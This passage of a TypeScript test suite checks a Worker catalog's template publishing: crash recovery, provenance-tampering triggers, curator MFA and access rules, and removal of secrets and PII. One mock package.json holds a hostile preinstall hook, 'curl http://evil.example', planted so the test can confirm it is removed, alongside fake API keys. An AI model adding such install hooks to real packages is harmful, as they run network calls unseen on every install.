         id, template_id, organization_id, version_number, changelog,
         compatibility_requirements_json, blueprint_json, validation_json,
         checksum_sha256, is_published, published_by, published_at, created_at,
         catalog_repository_id, source_commit_sha, evaluation_run_id,
         verification_id, promotion_candidate_id, policy_version,
         validator_version, build_classification, external_dependencies_json
       ) VALUES (?, ?, NULL, 1, 'Initial', '{}', ?, '{}', 'deadbeef', 1, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, '[]')`
    )
      .bind(
        preVerId,
        preTplId,
        JSON.stringify(candA1.blueprint),
        curator.user.id,
        now,
        now,
        repoA.id,
        commit1,
        evalA1.id,
        verA1.id,
        candA1.id,
        candA1.policyVersion,
        candA1.validatorVersion,
        candA1.buildClassification
      )
      .run();

    // Retry publish -> must heal cleanly to existing preTplId/preVerId without TEMPLATE_ALREADY_EXISTS or duplicate versions
    const healARes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${candA1.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ action: 'publish' }),
      }),
      ctx.env
    );
    expect(healARes.status).toBe(200);
    const healABody = (await healARes.json()) as {
      candidate: CatalogPromotionCandidateRecord;
      template: { id: string };
      version: { id: string; versionNumber: number };
    };
    expect(healABody.candidate.lifecycleStatus).toBe('published');
    expect(healABody.template.id).toBe(preTplId);
    expect(healABody.version.id).toBe(preVerId);
    expect(healABody.version.versionNumber).toBe(1);

    // Case B: new_version v2 version row committed, parent template & candidate crashed before update
    repoMap['cloudflare/partial-recover'].commitSha = commit2;
    repoMap['cloudflare/partial-recover'].files['src/index.ts'] =
      `export default { async fetch() { return new Response("recover-v2"); } };`;
    await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/partial-recover',
      latestCommitSha: commit2,
      licenseSpdx: 'MIT',
    });
    const evalA2 = await evaluateCatalogRepository(ctx.env, repoA.id);
    const { verification: verA2 } = await approveRepo({
      ctx,
      curator,
      repoId: repoA.id,
      commitSha: commit2,
      evaluationRunId: evalA2.id,
    });
    const { candidate: candA2 } = await createCandidate({ ctx, curator, repoId: repoA.id });
    const preV2Id = 'ver-partial-case-b-v2';

    await ctx.env.DB.prepare(
      `INSERT INTO application_template_versions (
         id, template_id, organization_id, version_number, changelog,
         compatibility_requirements_json, blueprint_json, validation_json,
         checksum_sha256, is_published, published_by, published_at, created_at,
         catalog_repository_id, source_commit_sha, evaluation_run_id,
         verification_id, promotion_candidate_id, policy_version,
         validator_version, build_classification, external_dependencies_json
       ) VALUES (?, ?, NULL, 2, 'v2', '{}', ?, '{}', 'deadbeef2', 1, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, '[]')`
    )
      .bind(
        preV2Id,
        preTplId,
        JSON.stringify(candA2.blueprint),
        curator.user.id,
        now,
        now,
        repoA.id,
        commit2,
        evalA2.id,
        verA2.id,
        candA2.id,
        candA2.policyVersion,
        candA2.validatorVersion,
        candA2.buildClassification
      )
      .run();

    const healBRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${candA2.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ action: 'publish' }),
      }),
      ctx.env
    );
    expect(healBRes.status).toBe(200);
    const healBBody = (await healBRes.json()) as { version: { id: string; versionNumber: number } };
    expect(healBBody.version.id).toBe(preV2Id);
    expect(healBBody.version.versionNumber).toBe(2);

    const totalVersionsA = await ctx.env.DB.prepare(
      `SELECT COUNT(*) AS cnt FROM application_template_versions WHERE template_id = ?`
    )
      .bind(preTplId)
      .first<{ cnt: number }>();
    expect(Number(totalVersionsA?.cnt)).toBe(2);

    // Case C: Orphan unbacked platform_catalog template (template created, version missing) must NOT appear to tenants,
    // and publish retry must recover missing v1 AND tolerate an audit_logs failure cleanly!
    const repoC = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/unbacked-recover',
      latestCommitSha: commit1,
      licenseSpdx: 'MIT',
    });
    const evalC1 = await evaluateCatalogRepository(ctx.env, repoC.id);
    const { verification: verC1 } = await approveRepo({
      ctx,
      curator,
      repoId: repoC.id,
      commitSha: commit1,
      evaluationRunId: evalC1.id,
    });
    const { candidate: candC1 } = await createCandidate({ ctx, curator, repoId: repoC.id });

    const unbackedTplId = 'tpl-unbacked-case-c';
    const unbackedVerId = 'ver-unbacked-case-c';
    await ctx.env.DB.prepare(
      `INSERT INTO application_templates (
         id, organization_id, source_type, slug, name, description,
         category, application_type, status, source_project_id,
         catalog_repository_id, catalog_repo_full_name, catalog_subdir_path,
         latest_source_commit_sha, latest_evaluation_run_id, latest_verification_id,
         promotion_candidate_id, build_classification,
         latest_version_number, latest_version_id, preview_compatible,
         created_by, updated_by, created_at, updated_at
       ) VALUES (?, NULL, 'platform_catalog', 'unbacked-recover', 'unbacked-recover', 'desc',
         'api', 'worker-api', 'published', NULL, ?, ?, '', ?, ?, ?, ?, ?, 1, ?, 1, ?, ?, ?, ?)`
    )
      .bind(
        unbackedTplId,
        repoC.id,
        'cloudflare/unbacked-recover',
        commit1,
        evalC1.id,
        verC1.id,
        candC1.id,
        candC1.buildClassification,
        unbackedVerId,
        curator.user.id,
        curator.user.id,
        now,
        now
      )
      .run();

    // Unbacked template must NOT appear in tenant listTemplates or getTemplateDetail
    const tenantListRes = await ctx.app.fetch(
      new Request('https://test.worker-manager.local/api/templates', {
        headers: { Cookie: `wm_session=${tenant.sessionToken}` },
      }),
      ctx.env
    );
    expect(tenantListRes.status).toBe(200);
    const tenantList = (await tenantListRes.json()) as TemplateListResponse;
    expect(tenantList.platformCatalog.some((t) => t.id === unbackedTplId)).toBe(false);

    const tenantDetailRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/templates/${unbackedTplId}`, {
        headers: { Cookie: `wm_session=${tenant.sessionToken}` },
      }),
      ctx.env
    );
    expect(tenantDetailRes.status).toBe(404);

    // Temporarily force audit_logs insert failure to prove audit failure does NOT abort or desync publication
    await ctx.env.DB.prepare(
      `CREATE TRIGGER trg_test_fail_audit BEFORE INSERT ON audit_logs BEGIN SELECT RAISE(ABORT, 'Audit DB outage simulation'); END;`
    ).run();

    const healCRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${candC1.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ action: 'publish' }),
      }),
      ctx.env
    );
    expect(healCRes.status).toBe(200);
    await ctx.env.DB.prepare(`DROP TRIGGER IF EXISTS trg_test_fail_audit`).run();

    const healCBody = (await healCRes.json()) as {
      candidate: CatalogPromotionCandidateRecord;
      template: { id: string };
      version: { id: string; versionNumber: number };
    };
    expect(healCBody.candidate.lifecycleStatus).toBe('published');
    expect(healCBody.template.id).toBe(unbackedTplId);
    expect(healCBody.version.id).toBe(unbackedVerId);

    // Now tenant detail & list succeed for the recovered backed template!
    const tenantDetailRecovered = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/templates/${unbackedTplId}`, {
        headers: { Cookie: `wm_session=${tenant.sessionToken}` },
      }),
      ctx.env
    );
    expect(tenantDetailRecovered.status).toBe(200);
    const recDetail = (await tenantDetailRecovered.json()) as TemplateDetailResponse;
    expect(recDetail.versions).toHaveLength(1);
  });

  it('4. blocks direct SQL provenance tampering and enforces live eligibility across commit, eval, approval, repo state, license, security, and evidence changes', async () => {
    const commitA = '1111000011110000111100001111000011110000';
    const commitB = '2222000022220000222200002222000022220000';
    const repoMap: Record<string, MockRepoSpec> = {
      'cloudflare/elig-worker': {
        commitSha: commitA,
        files: {
          'wrangler.toml': `name = "elig-worker"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'package.json': JSON.stringify({ name: 'elig-worker', license: 'MIT' }),
          LICENSE: 'MIT License',
          'src/index.ts': `export default { async fetch() { return new Response("clean"); } };`,
        },
      },
      'cloudflare/other-repo': {
        commitSha: commitA,
        files: {
          'wrangler.toml': `name = "other-repo"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'package.json': JSON.stringify({ name: 'other-repo', license: 'MIT' }),
          LICENSE: 'MIT License',
          'src/index.ts': `export default { async fetch() { return new Response("other"); } };`,
        },
      },
    };
    const ctx = createTestEnv(createGithubMockFetch(repoMap));
    cleanups.push(ctx.cleanup);

    const curator = await setupVerifiedCurator(ctx, 'curator-elig@example.com', 'Elig Curator', 'Elig Org');
    const repo = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/elig-worker',
      latestCommitSha: commitA,
      licenseSpdx: 'MIT',
    });
    const otherRepo = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/other-repo',
      latestCommitSha: commitA,
      licenseSpdx: 'MIT',
    });

    const evalA = await evaluateCatalogRepository(ctx.env, repo.id);
    const otherEval = await evaluateCatalogRepository(ctx.env, otherRepo.id);
    const { verification: verifA } = await approveRepo({
      ctx,
      curator,
      repoId: repo.id,
      commitSha: commitA,
      evaluationRunId: evalA.id,
    });
    const { verification: otherVerif } = await approveRepo({
      ctx,
      curator,
      repoId: otherRepo.id,
      commitSha: commitA,
      evaluationRunId: otherEval.id,
    });

    const { candidate: candA } = await createCandidate({ ctx, curator, repoId: repo.id });

    // 4.1 Direct SQL provenance tampering tests
    const now = new Date().toISOString();
    // Substituting other repo's verification when creating platform_catalog template directly -> MUST ABORT
    await expect(
      ctx.env.DB.prepare(
        `INSERT INTO application_templates (
           id, organization_id, source_type, slug, name, description,
           category, application_type, status, source_project_id,
           catalog_repository_id, catalog_repo_full_name, catalog_subdir_path,
           latest_source_commit_sha, latest_evaluation_run_id, latest_verification_id,
           promotion_candidate_id, build_classification,
           latest_version_number, latest_version_id, preview_compatible,
           created_by, updated_by, created_at, updated_at
         ) VALUES ('bad-tpl-1', NULL, 'platform_catalog', 'bad-1', 'bad', '',
           'api', 'worker-api', 'published', NULL, ?, 'cloudflare/elig-worker', '',
           ?, ?, ?, ?, 'clareos_module_ready', 1, 'bad-ver-1', 1, ?, ?, ?, ?)`
      )
        .bind(repo.id, commitA, evalA.id, otherVerif.id, candA.id, curator.user.id, curator.user.id, now, now)
        .run()
    ).rejects.toThrow(/approval|curator|provenance/i);

    // Direct SQL candidate publish pointing to unbacked fake template -> MUST ABORT
    await expect(
      ctx.env.DB.prepare(
        `UPDATE catalog_template_promotion_candidates
         SET lifecycle_status = 'published',
             reviewed_by = ?,
             published_template_id = 'nonexistent-tpl',
             published_template_version_id = 'nonexistent-ver',
             published_version_number = 1,
             published_at = ?
         WHERE id = ?`
      )
        .bind(curator.user.id, now, candA.id)
        .run()
    ).rejects.toThrow(/backed platform template/i);

    // 4.2 License change to proprietary / restricted blocks live eligibility & publish
    await ctx.env.DB.prepare(`UPDATE catalog_repositories SET license_spdx = 'UNLICENSED' WHERE id = ?`)
      .bind(repo.id)
      .run();
    const pubLicenseFail = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${candA.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ action: 'publish' }),
      }),
      ctx.env
    );
    expect(pubLicenseFail.status).toBe(409);

    // Restore MIT license, then test repo disabled/archived -> blocks publish & marks stale
    await ctx.env.DB.prepare(`UPDATE catalog_repositories SET license_spdx = 'MIT', archived = 1 WHERE id = ?`)
      .bind(repo.id)
      .run();
    const eligArchived = await evaluateTemplatePromotionEligibility(ctx.env, repo.id);
    expect(eligArchived.eligibility.eligible).toBe(false);
    expect(eligArchived.eligibility.checks.repoAndClassificationAllowed).toBe(false);

    // 4.3 Restore active repo, advance to commitB with critical finding / truncated evidence -> blocks promotion
    await ctx.env.DB.prepare(`UPDATE catalog_repositories SET archived = 0 WHERE id = ?`).bind(repo.id).run();
    // Create fresh candidate on commitA first? Wait: repo was archived so candA stays or wait - let's test truncated + critical finding on otherRepo!
    repoMap['cloudflare/other-repo'].commitSha = commitB;
    repoMap['cloudflare/other-repo'].truncated = true;
    await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/other-repo',
      latestCommitSha: commitB,
      licenseSpdx: 'MIT',
    });
    const evalTruncated = await evaluateCatalogRepository(ctx.env, otherRepo.id);
    const eligTruncated = await evaluateTemplatePromotionEligibility(ctx.env, otherRepo.id);
    expect(eligTruncated.eligibility.eligible).toBe(false);
    expect(evalTruncated.evaluationStatus).not.toBe('completed');

    // Critical security finding on commitB even when tree is complete -> blocks promotion
    repoMap['cloudflare/other-repo'].truncated = false;
    repoMap['cloudflare/other-repo'].files['src/index.ts'] =
      `const cmd = "eval"; eval("return 1"); export default { async fetch() { return new Response(cmd); } };`;
    const evalCrit = await evaluateCatalogRepository(ctx.env, otherRepo.id);
    expect(evalCrit.evaluationStatus).toBe('completed');
    const eligCrit = await evaluateTemplatePromotionEligibility(ctx.env, otherRepo.id);
    expect(eligCrit.eligibility.eligible).toBe(false);

    // Verify commitA candidate on repo became invalid/blocked once commitB arrives
    repoMap['cloudflare/elig-worker'].commitSha = commitB;
    await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/elig-worker',
      latestCommitSha: commitB,
      licenseSpdx: 'MIT',
    });
    const pubStaleRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${candA.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ action: 'publish' }),
      }),
      ctx.env
    );
    expect(pubStaleRes.status).toBe(409);
    expect(((await pubStaleRes.json()) as { code?: string }).code).toBe('CANDIDATE_STALE');
    expect(verifA.id).toBeTruthy();
  });

  it('5. enforces curator RBAC, agency delegation denial, MFA/email/revocation checks, secret/PII stripping, and monorepo pinned-commit static safety', async () => {
    const commitSha = '5555aaaa5555aaaa5555aaaa5555aaaa5555aaaa';
    const requestedUrls: string[] = [];
    const repoMap: Record<string, MockRepoSpec> = {
      'cloudflare/monorepo-example': {
        commitSha,
        files: {
          'packages/root-secret/wrangler.toml': `name = "sibling-root"\nmain = "index.ts"\n`,
          'packages/root-secret/index.ts': `export const S = "sk_live_ROOT_SIBLING_SHOULD_BE_EXCLUDED";`,
          'examples/kv-app/wrangler.toml': [
            'name = "kv-app"',
            'main = "src/index.ts"',
            'compatibility_date = "2026-01-01"',
            'account_id = "abcdef0123456789abcdef0123456789"',
            'zone_id = "0123456789abcdef0123456789abcdef"',
            '[[kv_namespaces]]',
            'binding = "CACHE"',
            'id = "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee"',
            '[vars]',
            'PUBLIC_ORIGIN = "https://demo.example"',
          ].join('\n'),
          'examples/kv-app/package.json': JSON.stringify({
            name: 'kv-app',
            license: 'Apache-2.0',
            scripts: { preinstall: 'curl http://evil.example', test: 'vitest run' },
          }),
          'examples/kv-app/.dev.vars.example': 'API_TOKEN=<replace_me>\nDEBUG=false\n',
          'examples/kv-app/src/index.ts':
            `// maintainer: dev@private-corp.example\nexport default { async fetch() { return new Response("kv-ok"); } };`,
        },
      },
    };

    const ctx = createTestEnv(createGithubMockFetch(repoMap, requestedUrls));
    cleanups.push(ctx.cleanup);

    const curator = await setupVerifiedCurator(
      ctx,
      'curator-sec@example.com',
      'Security Curator',
      'Curator Org'
    );
    const nonCurator = await registerTestUser(ctx.app, ctx.env, {
      email: 'org-admin@example.com',
      fullName: 'Org Admin',
      organizationName: 'Client Org',
    });
    await markEmailVerified(ctx, nonCurator.user.id);

    const repo = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/monorepo-example',
      subdirPath: 'examples/kv-app',
      isMonorepoEntry: true,
      latestCommitSha: commitSha,
      licenseSpdx: 'Apache-2.0',
    });
    const evalRun = await evaluateCatalogRepository(ctx.env, repo.id);
    await approveRepo({
      ctx,
      curator,
      repoId: repo.id,
      commitSha,
      evaluationRunId: evalRun.id,
      publicSummary: 'Safe public summary.',
    });

    // 5.1 Verify all GitHub requests during eval + blueprint generation used the pinned commitSha, never branch names!
    const state = await evaluateTemplatePromotionEligibility(ctx.env, repo.id);
    expect(state.eligibility.eligible).toBe(true);
    const built = await buildCatalogTemplateBlueprintFromEvidence({
      env: ctx.env,
      repository: state.repository,
      evaluation: state.latestEvaluation!,
      buildClassification: state.eligibility.buildClassification,
    });
    expect(built.validationResult.valid).toBe(true);
    for (const u of requestedUrls) {
      expect(u).not.toMatch(/\/git\/trees\/main(?:\?|$)/);
      expect(u).not.toMatch(/\?ref=main\b/);
    }
    // Starter files must strictly stay inside monorepo subdir 'examples/kv-app' and strip PII email
    expect(built.sourceEvidence.starterFilesIncluded.every((p) => !p.includes('root-secret'))).toBe(true);
    const serialized = JSON.stringify(built.blueprint);
    expect(serialized).not.toContain('ROOT_SIBLING_SHOULD_BE_EXCLUDED');
    expect(serialized).not.toContain('dev@private-corp.example');
    expect(serialized).not.toContain('abcdef0123456789abcdef0123456789');
    expect(serialized).not.toContain('aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee');
    expect(serialized).not.toContain('curl http://evil.example');

    // Malformed blueprint rejection
    const malformedValidation = validateCatalogPromotionBlueprint({
      blueprint: {
        ...built.blueprint,
        envVars: [{ name: 'DB_SECRET', description: 'leak', required: true, defaultValue: 'ghp_1234567890abcdefghij1234567890' }],
      },
      evaluation: state.latestEvaluation!,
      buildClassification: state.eligibility.buildClassification,
    });
    expect(malformedValidation.valid).toBe(false);

    // 5.2 Invalid path IDs rejected cleanly with 400
    const badPathRes = await ctx.app.fetch(
      new Request('https://test.worker-manager.local/api/catalog/curator/repositories/bad$id!/promotion', {
        headers: { Cookie: `wm_session=${curator.sessionToken}` },
      }),
      ctx.env
    );
    expect(badPathRes.status).toBe(400);

    // 5.3 Curator inside delegated agency context MUST be denied (403)
    const clientOrgId = nonCurator.user.organizationId;
    await ctx.env.DB.prepare(
      `INSERT INTO agency_client_relationships (
         id, agency_organization_id, client_organization_id, status,
         access_preset, granted_levels_json, granted_permissions_json,
         created_by, approved_by, approved_at, created_at, updated_at
       ) VALUES ('rel-1', ?, ?, 'active', 'developer', '["overview"]', '["projects.read"]', ?, ?, ?, ?, ?)`
    )
      .bind(
        curator.user.organizationId,
        clientOrgId,
        nonCurator.user.id,
        nonCurator.user.id,
        new Date().toISOString(),
        new Date().toISOString(),
        new Date().toISOString()
      )
      .run();
    await ctx.env.DB.prepare(
      `UPDATE sessions SET active_client_relationship_id = 'rel-1', active_client_organization_id = ? WHERE user_id = ?`
    )
      .bind(clientOrgId, curator.user.id)
      .run();

    const delegatedDenied = await ctx.app.fetch(
      new Request('https://test.worker-manager.local/api/catalog/curator/promotions', {
        headers: { Cookie: `wm_session=${curator.sessionToken}` },
      }),
      ctx.env
    );
    expect(delegatedDenied.status).toBe(403);

    // Clear delegated context -> works again
    await ctx.env.DB.prepare(
      `UPDATE sessions SET active_client_relationship_id = NULL, active_client_organization_id = NULL WHERE user_id = ?`
    )
      .bind(curator.user.id)
      .run();

    // 5.4 MFA-enabled curator without mfa_verified=1 -> 403
    await ctx.env.DB.prepare(`UPDATE users SET mfa_enabled = 1 WHERE id = ?`).bind(curator.user.id).run();
    await ctx.env.DB.prepare(`UPDATE sessions SET mfa_verified = 0 WHERE user_id = ?`).bind(curator.user.id).run();
    const unverifiedMfa = await ctx.app.fetch(
      new Request('https://test.worker-manager.local/api/catalog/curator/promotions', {
        headers: { Cookie: `wm_session=${curator.sessionToken}` },
      }),
      ctx.env
    );
    expect(unverifiedMfa.status).toBe(403);

    await ctx.env.DB.prepare(`UPDATE users SET mfa_enabled = 0 WHERE id = ?`).bind(curator.user.id).run();

    // 5.5 Create candidate, publish, and confirm tenant endpoints NEVER leak curator private notes or curator email
    const { candidate } = await createCandidate({ ctx, curator, repoId: repo.id });
    const pubRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${candidate.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({
          action: 'publish',
          reviewNotes: 'TOP_SECRET_PRIVATE_REVIEW_NOTE_999',
          publicReviewSummary: 'Safe public summary.',
        }),
      }),
      ctx.env
    );
    expect(pubRes.status).toBe(200);
    const pubJson = (await pubRes.json()) as { template: { id: string } };

    // Curator view sees private notes; public tenant endpoints MUST NOT expose private review notes or curator email
    const curDetailRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/repositories/${repo.id}/promotion`, {
        headers: { Cookie: `wm_session=${curator.sessionToken}` },
      }),
      ctx.env
    );
    expect(curDetailRes.status).toBe(200);
    const curDetail = (await curDetailRes.json()) as CatalogCuratorPromotionDetailResponse;
    expect(curDetail.candidates[0].reviewNotes).toContain('TOP_SECRET_PRIVATE_REVIEW_NOTE_999');

    const [pubRepoPromoRes, tenantTplDetailRes] = await Promise.all([
      ctx.app.fetch(
        new Request(`https://test.worker-manager.local/api/catalog/repositories/${repo.id}/promotion`, {
          headers: { Cookie: `wm_session=${nonCurator.sessionToken}` },
        }),
        ctx.env
      ),
      ctx.app.fetch(
        new Request(`https://test.worker-manager.local/api/templates/${pubJson.template.id}`, {
          headers: { Cookie: `wm_session=${nonCurator.sessionToken}` },
        }),
        ctx.env
      ),
    ]);
    expect(pubRepoPromoRes.status).toBe(200);
    expect(tenantTplDetailRes.status).toBe(200);

    const combinedPublicText = (await pubRepoPromoRes.text()) + (await tenantTplDetailRes.text());
    expect(combinedPublicText).not.toContain('TOP_SECRET_PRIVATE_REVIEW_NOTE_999');
    expect(combinedPublicText).not.toContain('CONFIDENTIAL_CURATOR_NOTE_SECRET_INTERNAL_ONLY');
    expect(combinedPublicText).not.toContain('curator-sec@example.com');

    // Tenant admin cannot mutate or delete published platform_catalog template
    const tenantDeleteRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/templates/${pubJson.template.id}`, {
        method: 'DELETE',
        headers: authHeaders(nonCurator.sessionToken, nonCurator.csrfToken),
      }),
      ctx.env
    );
    expect(tenantDeleteRes.status).toBe(403);

    // Revoking curator immediately blocks all promotion actions
    await revokeCatalogCuratorAccess(ctx.env, {
      userId: curator.user.id,
      revokedBy: 'closeout-audit',
      reason: 'Curator privilege audit test',
    });
    const afterRevokeRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/templates/${pubJson.template.id}/archive`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ archived: true }),
      }),
      ctx.env
    );
    expect(afterRevokeRes.status).toBe(403);
  });

  it('6. enforces explicit 9-state promotion candidate transition matrix and initial insert guards at DB trigger level', async () => {
    const commit1 = '9999aaaa9999aaaa9999aaaa9999aaaa9999aaaa';
    const repoMap: Record<string, MockRepoSpec> = {
      'cloudflare/matrix-worker': {
        commitSha: commit1,
        files: {
          'wrangler.toml': `name = "matrix-worker"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'package.json': JSON.stringify({ name: 'matrix-worker', license: 'MIT' }),
          LICENSE: 'MIT License',
          'src/index.ts': `export default { async fetch() { return new Response("matrix"); } };`,
        },
      },
    };
    const ctx = createTestEnv(createGithubMockFetch(repoMap));
    cleanups.push(ctx.cleanup);

    const curator = await setupVerifiedCurator(ctx, 'curator-matrix@example.com', 'Matrix Curator', 'Matrix Org');
    const repo = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/matrix-worker',
      latestCommitSha: commit1,
      licenseSpdx: 'MIT',
    });
    const eval1 = await evaluateCatalogRepository(ctx.env, repo.id);
    const { verification } = await approveRepo({
      ctx,
      curator,
      repoId: repo.id,
      commitSha: commit1,
      evaluationRunId: eval1.id,
    });

    const now = new Date().toISOString();
    // Disallow inserting directly in changes_requested or stale states
    await expect(
      ctx.env.DB.prepare(
        `INSERT INTO catalog_template_promotion_candidates (
           id, catalog_repository_id, repo_full_name, subdir_path, source_commit_sha,
           evaluation_run_id, verification_id, promotion_mode, lifecycle_status,
           template_name, template_slug, blueprint_json, build_classification,
           policy_version, validator_version, created_by, created_at, updated_at
         ) VALUES ('bad-init-1', ?, 'cloudflare/matrix-worker', '', ?, ?, ?, 'create_new', 'changes_requested',
           'Matrix', 'matrix', '{}', 'clareos_module_ready', 'p1', 'v1', ?, ?, ?)`
      )
        .bind(repo.id, commit1, eval1.id, verification.id, curator.user.id, now, now)
        .run()
    ).rejects.toThrow(/pre-review lifecycle status/i);

    const { candidate } = await createCandidate({ ctx, curator, repoId: repo.id });
    expect(candidate.lifecycleStatus).toBe('ready_for_review');

    // Backward transition ready_for_review -> candidate_created is rejected
    await expect(
      ctx.env.DB.prepare(`UPDATE catalog_template_promotion_candidates SET lifecycle_status = 'candidate_created' WHERE id = ?`)
        .bind(candidate.id)
        .run()
    ).rejects.toThrow(/Invalid promotion candidate lifecycle transition/i);

    // Request changes -> changes_requested
    const reqChangesRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${candidate.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ action: 'request_changes', reason: 'Needs tighter blueprint defaults.' }),
      }),
      ctx.env
    );
    expect(reqChangesRes.status).toBe(200);

    // Cannot revert from changes_requested -> candidate_created or publish without revalidating to ready_for_review
    await expect(
      ctx.env.DB.prepare(`UPDATE catalog_template_promotion_candidates SET lifecycle_status = 'candidate_created' WHERE id = ?`)
        .bind(candidate.id)
        .run()
    ).rejects.toThrow(/Invalid promotion candidate lifecycle transition/i);

    await expect(
      ctx.env.DB.prepare(`UPDATE catalog_template_promotion_candidates SET lifecycle_status = 'published' WHERE id = ?`)
        .bind(candidate.id)
        .run()
    ).rejects.toThrow(/ready_for_review/i);
  });
});
